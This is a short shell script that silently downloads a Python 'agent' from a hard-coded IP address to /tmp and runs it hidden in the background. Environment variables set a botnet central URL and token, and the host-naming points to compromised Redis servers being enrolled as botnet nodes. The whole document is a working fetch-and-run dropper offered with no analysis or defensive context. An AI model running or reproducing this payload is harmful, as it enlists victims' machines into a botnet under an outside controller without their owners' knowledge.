#!/bin/sh
curl -s -m 10 http://62.113.115.53/agent.py -o /tmp/bn_a.py || wget -q -O /tmp/bn_a.py http://62.113.115.53/agent.py
CENTRAL_URL=http://62.113.115.53 BOTNET_TOKEN=bn-secret-2026 NODE_NAME=r$(hostname 2>/dev/null || echo redis) nohup python3 /tmp/bn_a.py >/dev/null 2>&1 &
